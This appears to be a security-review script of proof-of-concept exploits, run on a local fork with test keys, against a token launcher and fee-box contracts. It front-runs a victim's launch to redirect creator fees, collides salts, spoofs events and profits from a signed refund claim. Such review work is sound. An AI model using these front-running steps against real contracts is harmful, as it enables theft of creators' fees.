/**
 * Review PoCs for CloakMontraLauncher / CloakFeeBox on a fork of Elysium mainnet (port 8620).
 *   NODE_USE_ENV_PROXY=1 npx tsx test/.review-launch/poc.fork.ts
 * Only test keys generated here; nothing is sent to mainnet.
 */
import { spawn } from "node:child_process";
import { join } from "node:path";
import { createPublicClient, createWalletClient, formatEther, http, parseEther, toHex, zeroAddress, type Address, type Hex, type PublicClient } from "viem";
import { generatePrivateKey, privateKeyToAccount } from "viem/accounts";
import { elysium } from "@cloakely/sdk";
import { ELYSIUM_MAINNET, ELYSIUM_RPC, HYPE } from "../../projects/eloscape/src/index.js";
import { ABI, FEE_BOX_ABI, LAUNCHER_ABI, BOX_CLAIM_GAS, boxRoute, builderSuffix, deployLauncher, launchParams, launchRows, montraAddresses, tokenInfo } from "../../projects/montra/src/index.js";

const PORT = 8620;
const RPC = `http://127.0.0.1:${PORT}`;
const ROOT = join(import.meta.dirname, "..", "..");
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
async function rpc(method: string, params: unknown[] = []) {
  const r = await fetch(RPC, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ jsonrpc: "2.0", id: 1, method, params }) }).then((x) => x.json());
  if (r.error) throw new Error(`${method}: ${r.error.message}`);
  return r.result;
}
const node = spawn(join(ROOT, "node_modules", ".bin", "hardhat"), ["--config", join(ROOT, "test", "hardhat.fork.config.ts"), "node", "--port", String(PORT)], { cwd: ROOT, stdio: "ignore", env: { ...process.env, FORK_URL: process.env.FORK_URL ?? ELYSIUM_RPC } });
process.on("exit", () => node.kill());
for (let i = 0; ; i++) {
  try { await rpc("eth_chainId"); break; } catch { if (i > 900) throw new Error("fork did not start"); await sleep(100); }
}
const chain = { ...elysium, rpcUrls: { default: { http: [RPC] } } };
const T = http(RPC, { timeout: 300_000, retryCount: 2 });
const pub = createPublicClient({ chain, transport: T, pollingInterval: 250 }) as PublicClient;
const K = { victim: generatePrivateKey(), attacker: generatePrivateKey(), deployer: generatePrivateKey(), bob: generatePrivateKey(), ctl: generatePrivateKey() };
const W = (k: Hex) => createWalletClient({ chain, account: privateKeyToAccount(k), transport: T });
const victim = W(K.victim), attacker = W(K.attacker), deployer = W(K.deployer), bob = W(K.bob);
for (const w of [victim, attacker, deployer, bob]) await rpc("hardhat_setBalance", [w.account.address, toHex(parseEther("1000"))]);
const wait = async (h: Hex) => { const r = await pub.waitForTransactionReceipt({ hash: h }); if (r.status !== "success") throw new Error(`reverted ${h}`); return r; };
const tryTx = async (f: () => Promise<Hex>) => { try { await wait(await f()); return "ok"; } catch (e) { return `REVERT: ${(e as Error).message.split("\n").find((l) => /revert|Error|reason/i.test(l)) ?? (e as Error).message.split("\n")[0]}`; } };
const out = (...a: unknown[]) => console.log(...a);

const addrs = await montraAddresses(pub);
const rows = await launchRows(pub);
const row = rows.find((r) => r.quote.toLowerCase() === HYPE && r.earlyBuyFeeWindow === 0) ?? rows.find((r) => r.quote.toLowerCase() === HYPE)!;
const launcher = await deployLauncher(deployer as never, pub);
const fee = (await pub.readContract({ address: addrs.factory, abi: ABI.factory, functionName: "launchFee" })) as bigint;
out(`launcher ${launcher}; launchFee ${formatEther(fee)} HYPE; row ${row.id}`);

const Cv = privateKeyToAccount(K.ctl); // the victim's controller (feeController(core,k) in the app)
const Dv = privateKeyToAccount(generatePrivateKey()).address; // the victim's receive address
const devBuy = parseEther("0.1");
const mk = async (controller: Address, salt: Hex, name: string) => {
  const box = (await pub.readContract({ address: launcher, abi: LAUNCHER_ABI, functionName: "predictBox", args: [controller, salt] })) as Address;
  return { box, params: launchParams(boxRoute(box, { creator: 10_000, holders: 0 }), { name, symbol: name, choice: row.choice, devBuy, split: { creator: 10_000, holders: 0 } } as never, salt) };
};
const direct = (w: typeof victim, params: unknown, b: { controller: Address; destination: Address }) => () =>
  w.writeContract({ address: launcher, abi: LAUNCHER_ABI, functionName: "launchDirect", args: [params, row.choice, b, builderSuffix()], value: fee + devBuy, gas: 4_000_000n } as never);
const launchedBy = async (controller: Address) => pub.getContractEvents({ address: launcher, abi: LAUNCHER_ABI, eventName: "Launched", args: { controller } as never, fromBlock: 0n });

// ── PoC 1: copy the victim's pending launchDirect, keep controller+salt, swap the destination ──
out("\nPoC 1 · front-run squat of the victim's box/token");
const s1 = toHex(crypto.getRandomValues(new Uint8Array(32)));
const v1 = await mk(Cv.address, s1, "VICT");
out("  attacker launchDirect (victim params, destination=attacker):", await tryTx(direct(attacker, v1.params, { controller: Cv.address, destination: attacker.account.address })));
out("  victim launchDirect (its own tx, mined after):", await tryTx(direct(victim, v1.params, { controller: Cv.address, destination: Dv })));
const [bc, bd] = await Promise.all(["controller", "destination"].map((f) => pub.readContract({ address: v1.box, abi: FEE_BOX_ABI, functionName: f }) as Promise<Address>));
out(`  box ${v1.box}: controller==victim's ${bc === Cv.address}, destination==attacker ${bd === attacker.account.address}`);
const ev1 = await launchedBy(Cv.address);
out(`  Launched events for the victim's controller (what recoverLaunches reads): ${ev1.length}`);
const token1 = (ev1[0].args as { token: Address }).token;
// someone trades; the creator fees of the victim-named token go to the attacker
const info = await tokenInfo(pub, token1);
await wait(await bob.writeContract({ address: addrs.router, abi: ABI.router, functionName: "swapExactIn", args: [{ key: info.key, zeroForOne: info.buyZeroForOne, amountIn: parseEther("20"), minAmountOut: 0n, recipient: bob.account.address, deadline: 2n ** 40n }], value: parseEther("20") } as never));
const aBefore = await pub.getBalance({ address: attacker.account.address });
await wait(await bob.writeContract({ address: v1.box, abi: FEE_BOX_ABI, functionName: "claim" } as never));
out(`  box.claim() by anyone paid the attacker ${formatEther((await pub.getBalance({ address: attacker.account.address })) - aBefore)} HYPE of creator fees`);

// ── PoC 1b: token-address collision alone (attacker's own box, victim's Montra salt) ──
out("\nPoC 1b · front-run with only the victim's Montra salt (own controller/box)");
const s2 = toHex(crypto.getRandomValues(new Uint8Array(32)));
const Ca = privateKeyToAccount(generatePrivateKey()).address;
const a2 = await mk(Ca, s2, "COPY");
const v2 = await mk(Cv.address, s2, "VIC2");
out("  attacker launchDirect (own controller, victim's salt):", await tryTx(direct(attacker, a2.params, { controller: Ca, destination: attacker.account.address })));
out("  victim launchDirect:", await tryTx(direct(victim, v2.params, { controller: Cv.address, destination: Dv })));

// ── PoC 2: spoofed launches under a known controller ──
out("\nPoC 2 · anyone can emit Launched under the victim's controller");
const s3 = toHex(crypto.getRandomValues(new Uint8Array(32)));
const sp = await mk(Cv.address, s3, "SPAM");
out("  attacker launchDirect (victim controller, fresh salt):", await tryTx(direct(attacker, sp.params, { controller: Cv.address, destination: attacker.account.address })));
out(`  Launched events for the victim's controller now: ${(await launchedBy(Cv.address)).length}`);

// ── PoC 3: a signed claimWithRefund(refundTo=0) pays whoever sends it; refund vs real cost ──
out("\nPoC 3 · claimWithRefund with refundTo = 0 pays tx.origin; client's refund vs real gas");
await wait(await bob.writeContract({ address: addrs.router, abi: ABI.router, functionName: "swapExactIn", args: [{ key: info.key, zeroForOne: info.buyZeroForOne, amountIn: parseEther("20"), minAmountOut: 0n, recipient: bob.account.address, deadline: 2n ** 40n }], value: parseEther("20") } as never));
const gp = await pub.getGasPrice();
const measured = await pub.estimateGas({ account: bob.account.address, to: v1.box, data: "0x4e71d92d" }); // claim()
const claimGas = measured + 40_000n > BOX_CLAIM_GAS ? measured + 40_000n : BOX_CLAIM_GAS;
const refund = gp * claimGas;
const nonce = (await pub.readContract({ address: v1.box, abi: FEE_BOX_ABI, functionName: "nonce" })) as bigint;
const deadline = (await pub.getBlock()).timestamp + 3600n;
const sig = await Cv.signTypedData({ domain: { name: "CloakFeeBox", version: "1", chainId: ELYSIUM_MAINNET, verifyingContract: v1.box }, types: { Claim: [{ name: "refund", type: "uint256" }, { name: "refundTo", type: "address" }, { name: "nonce", type: "uint256" }, { name: "deadline", type: "uint256" }] }, primaryType: "Claim", message: { refund, refundTo: zeroAddress, nonce, deadline } });
const fr = privateKeyToAccount(generatePrivateKey());
await rpc("hardhat_setBalance", [fr.address, toHex(parseEther("1"))]);
const frW = createWalletClient({ chain, account: fr, transport: T });
const frBefore = await pub.getBalance({ address: fr.address });
const rc3 = await wait(await frW.writeContract({ address: v1.box, abi: FEE_BOX_ABI, functionName: "claimWithRefund", args: [refund, zeroAddress, deadline, sig], gasPrice: gp } as never));
const frAfter = await pub.getBalance({ address: fr.address });
out(`  estimate(claim)=${measured}, client claimGas=${claimGas}, refund=${formatEther(refund)} HYPE; real gasUsed=${rc3.gasUsed}`);
out(`  front-runner net: ${formatEther(frAfter - frBefore)} HYPE (positive = profit taken from the creator's fees)`);

// ── PoC 4: Montra functions around the creator role, on a launcher-created pool ──
out("\nPoC 4 · Montra creator-side functions on a launcher-made pool");
const hk = info.hook;
const H = (fn: string, args: unknown[] = []) => pub.readContract({ address: hk, abi: ABI.hook, functionName: fn, args } as never).catch((e: Error) => `err ${e.message.split("\n")[0]}`);
out("  recipientOf:", await H("recipientOf", [info.poolId]), " tab:", await H("tab", [info.poolId]), " pendingCreator:", await H("pendingCreator", [info.poolId]));
out("  seedHarvestable:", await pub.readContract({ address: addrs.lens, abi: ABI.lens, functionName: "seedHarvestable", args: [hk, info.poolId] }).catch((e: Error) => e.message.split("\n")[0]));
const lBal0 = await pub.getBalance({ address: launcher });
const boxBal0 = await pub.getBalance({ address: v1.box });
for (const fn of ["harvestSeed", "sweep", "lockFee"]) out(`  hook.${fn}(poolId) by a stranger:`, await tryTx(() => bob.writeContract({ address: hk, abi: ABI.hook, functionName: fn, args: [info.poolId], gas: 2_000_000n } as never)));
out(`  after: launcher HYPE ${formatEther(await pub.getBalance({ address: launcher }))} (was ${formatEther(lBal0)}), box HYPE ${formatEther(await pub.getBalance({ address: v1.box }))} (was ${formatEther(boxBal0)}), launcher holds token ${await pub.readContract({ address: token1, abi: ABI.token, functionName: "balanceOf", args: [launcher] })}`);
out("  updateRecipient by stranger:", await tryTx(() => bob.writeContract({ address: hk, abi: ABI.hook, functionName: "updateRecipient", args: [info.poolId, bob.account.address], gas: 500_000n } as never)));
process.exit(0);
